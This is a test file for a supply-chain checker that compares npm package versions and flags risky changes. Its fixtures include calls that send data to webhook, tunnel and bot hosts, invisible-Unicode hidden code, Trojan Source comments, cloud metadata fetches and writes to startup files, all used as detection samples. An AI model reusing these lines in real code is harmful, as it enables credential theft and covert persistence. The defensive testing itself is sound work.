import { expect, test } from 'vitest';
import { checkUpdate } from '../src/check.ts';
import { format } from '../src/format.ts';
import { age } from '../src/words.ts';
import { main } from '../src/main.ts';
import type { Fetch } from '../src/registry.ts';
import { decide } from '../src/verdict.ts';
import { compare, fakeNet, js, rules, snapshot } from './helpers.ts';
import { compareSnapshots } from '../src/compare.ts';

// Version 0.2: the package already does everything a "first time" rule would notice.
const busy = "const https = require('https'), cp = require('child_process'); https.get('https://api.demo.dev'); cp.exec('ls'); eval(x);";
const gains = (code: string, from = busy) => rules(js(from, `${from}\n${code}`));
const none = { fixed: [], remaining: [], introduced: [] }, fixed = { ...none, fixed: [{ id: 'GHSA-1', summary: 's', malware: false }] };
const unseen = (s: string) => [...Buffer.from(s)].map(b => String.fromCodePoint(b < 16 ? 0xfe00 + b : 0xe0100 + b - 16)).join('');

test.each([
  ["https.request('https://webhook.site/abc').end(d)", 'drop-host'], ["https.request({ hostname: 'x1.oast.fun' })", 'drop-host'], ["f('https://a-b.trycloudflare.com/x')", 'drop-host'],
  ["f('https://discord.com/api/webhooks/123456/abc')", 'drop-host'], ["f('https://api.telegram.org/bot123456:AAE/sendMessage')", 'drop-host'], ["f('https://pastebin.com/raw/abcd')", 'drop-host'],
  ["https.request('http://45.61.150.83:8080/x').end(d)", 'host'], [`run(dec("${unseen("require('child_process')")}"))`, 'hidden-text'], [`// ${unseen('a hidden message')}`, 'hidden-text'],
  ['/*\u202e } \u2066if (isAdmin)\u2069 \u2066 begin admins only */', 'hidden-text'],
])('stops even in a package that already could do everything: %s', (code, rule) => { expect(gains(code)).toContain(`${rule}:stop`); });

test.each([
  "f('https://discord.com/api/v10/channels')", "f('https://api.telegram.org')", "f('http://192.168.1.4/x')", "f('http://127.0.0.1:3000')", "f('http://192.0.2.7/x')", "f('https://1.1.1.1/dns-query')", "f('https://mywebhook.site.other.dev')",
  "x = '👩‍👩‍👧‍👦 ❤️ 🏴\u{e0067}\u{e0062}\u{e0065}\u{e006e}\u{e0067}\u{e007f}'", "x = 'می‌خواهم'", "const marks = /[\u200b-\u200f\u202a-\u202e]/g;", "x = '\u2068name\u2069';", "f('https://169.254.169.254.example.org')",
])('no alarm for %s', code => { expect(gains(code).filter(r => r.endsWith(':stop'))).toEqual([]); });
test('a hidden comment is never ROUTINE and holds back a fix', () => {
  const c = js('var a = 1;', 'var a = 1; /*\u202e } \u2066if (isAdmin)\u2069*/');
  expect(decide(c, none).verdict).toBe('WAIT'); expect(decide(c, fixed).verdict).toBe('WAIT');
});
test('places that run code again later, and the keys of cloud machines', () => {
  const quiet = 'module.exports = 1;', path = "x = home + '/.bashrc'", flow = "x = '.github/workflows/a.yml'";
  expect(gains(path, quiet)).toEqual(['startup-path:note']);
  expect(gains(`${flow}; require('fs').writeFileSync(x, y)`, quiet)).toContain('startup-path:stop');
  expect(gains("fetch('http://169.254.169.254/latest/meta-data/iam/')", quiet)).toEqual(expect.arrayContaining(['secret-path:stop', 'network:stop']));
  expect(gains("x = 'edit your profile'; y = 'a.profile'", quiet)).toEqual([]);
});
test('a deprecated release is pointed out and holds back a fix', () => {
  const f = { 'index.js': '1' }, snap = (v: string, deprecated?: string) => snapshot(f, {}, v, { dist: { tarball: '' }, ...(deprecated ? { deprecated } : {}) });
  const c = compareSnapshots(snap('1.0.0'), snap('1.0.1', 'published by mistake'));
  expect(rules(c)).toEqual(['deprecated:note']); expect(decide(c, fixed).verdict).toBe('UNSURE');
  expect(rules(compareSnapshots(snap('1.0.0', 'old'), snap('1.0.1', 'old')))).toEqual([]);
});

const signs = (a: string, b: string) => js(a, b).hints.map(h => h.sign);
test.each([
  ['prototype', 'function set(o, k, v) { o[k] = v; }', "function set(o, k, v) {\n if (k === '__proto__') return;\n o[k] = v; }"],
  ['command', "function run(x) { return cp.exec('git ' + x); }", "function run(x) { return cp.execFile('git', [x]); }"],
  ['compare', 'function ok(a, b) { return a === b; }', 'function ok(a, b) { return crypto.timingSafeEqual(a, b); }'],
  ['path', 'function read(p) { return fs.read(p); }', "function read(p) {\n if (path.relative(root, p).startsWith('..')) throw 1;\n return fs.read(p); }"],
  ['escape', 'function html(s) { return s; }', 'function html(s) { return escapeHtml(s); }'],
  ['limit', 'function parse(s) { return go(s); }', "function parse(s) { if (s.length > 9) throw new Error('Input is too long'); return go(s); }"],
  ['origin', 'function on(e) { go(e); }', 'function on(e) { if (!allowedOrigins.has(e.origin)) return; go(e); }'],
  ['random', 'function id() { return Math.random(); }', 'function id() { return crypto.randomUUID(); }'],
  ['page', 'function send(r) { r.end(); }', "function send(r) { r.setHeader('X-Frame-Options', 'DENY'); r.end(); }"],
  ['words', 'function go(s) { return s.trim(); }', 'function go(s) {\n // an attacker could pass a huge string here\n return s.slice(0, 9).trim(); }'],
])('sees the shape of a quiet fix: %s', (sign, a, b) => { expect(signs(a, b)).toContain(sign); });
test.each([
  ['a guard that was there before', "function f(k) { if (k === '__proto__') return; return 1; }", "function f(k) { if (k === '__proto__') return; return 2; }"],
  ['ordinary code', 'function add(a, b) { return a + b; }', 'function add(a, b) { return b + a; }'], ['a shell that stays', "function r() { cp.exec('a'); }", "function r() { cp.exec('b'); }"], ['a short minified name', 'function f() { return 1; }', 'function f() { return rce(2); }'],
])('no hint for %s', (_, a, b) => { expect(signs(a, b)).toEqual([]); });
test('a hint adds urgency and never safety', () => {
  const c = js('function ok(a, b) { return a === b; }', "function ok(a, b) { return crypto.timingSafeEqual(a, b); }\nrequire('child_process').exec('x')");
  expect(c.hints.length).toBeGreaterThan(0); expect(decide(c, none).verdict).toBe('WAIT');
  const plain = decide(js('function ok(a, b) { return a === b; }', 'function ok(a, b) { return timingSafeEqual(a, b); }'), none);
  expect(plain.verdict).toBe('UNSURE'); expect(plain.reasons.join(' ')).toContain('looks like a security fix that is not listed yet');
});
test('the list of changes is read, tests are not', () => {
  const log = compare({ 'index.js': '1', 'CHANGELOG.md': '# 1.0.0\n' }, { 'index.js': '2', 'CHANGELOG.md': '# 1.0.1\n- Fixed a security issue in uploads\n# 1.0.0\n' });
  expect(log.hints).toMatchObject([{ sign: 'log', file: 'CHANGELOG.md', line: 2 }]);
  expect(compare({ 'index.js': '1', 'test/a.js': 'f(1)' }, { 'index.js': '1', 'test/a.js': 'escapeHtml(1)' }).hints).toEqual([]);
});

test('against an empty placeholder the answer says that everything is new', async () => {
  const net = fakeNet({ demo: { '0.0.0-stage': { files: { 'README.md': 'x' } }, '0.1.0': { files: { 'index.js': "fetch('https://a.other.dev')" } } } });
  const r = await checkUpdate('demo', { fetch: net.fetch });
  expect(r).toMatchObject({ verdict: 'WAIT', firstCode: true, hints: [] }); expect(r.reasons[0]).toMatch(/^The older version has no code/);
});
test('a short hiccup does not cost the answer, a real refusal is not repeated', async () => {
  const net = fakeNet({ demo: { '1.0.0': { files: { 'index.js': '1' } }, '1.0.1': { files: { 'index.js': '1' } } } }), seen = new Map<string, number>();
  const shaky = ((u: string, i?: RequestInit) => { const n = (seen.get(u) ?? 0) + 1; seen.set(u, n); return n > 1 ? net.fetch(u, i) : u.endsWith('.tgz') ? Promise.reject(new TypeError('fetch failed')) : Promise.resolve(new Response('', { status: 503 })); }) as Fetch;
  expect((await checkUpdate('demo', { fetch: shaky })).verdict).toBe('ROUTINE');
  await expect(checkUpdate('ghost', { fetch: net.fetch })).rejects.toThrow('no package called'); expect(net.asked.filter(u => u.endsWith('/ghost'))).toHaveLength(1);
});
test('how old a release is', async () => {
  const now = Date.parse('2026-06-10T12:00:00Z');
  expect(['2026-06-10T11:30:00Z', '2026-06-10T11:00:00Z', '2026-06-07T12:00:00Z', '2026-01-10T12:00:00Z', '2020-01-01', 'x'].map(t => age(t, now))).toEqual(['less than an hour ago', '1 hour ago', '3 days ago', '4 months ago', '6 years ago', undefined]);
  const r = await checkUpdate('demo', { fetch: fakeNet({ demo: { '1.0.0': { files: { a: '1' } }, '1.0.1': { files: { a: '1' }, time: new Date().toISOString() } } }).fetch });
  expect(format(r, { color: false, all: false })).toContain('1.0.1 was published less than an hour ago');
});
test('help names both commands', async () => { let out = ''; await main(['--help'], { out: s => { out += s; }, err: () => {}, color: false, version: '9' }); expect(out).toContain('freepratique check'); expect(out).toContain('freepratique lock'); });
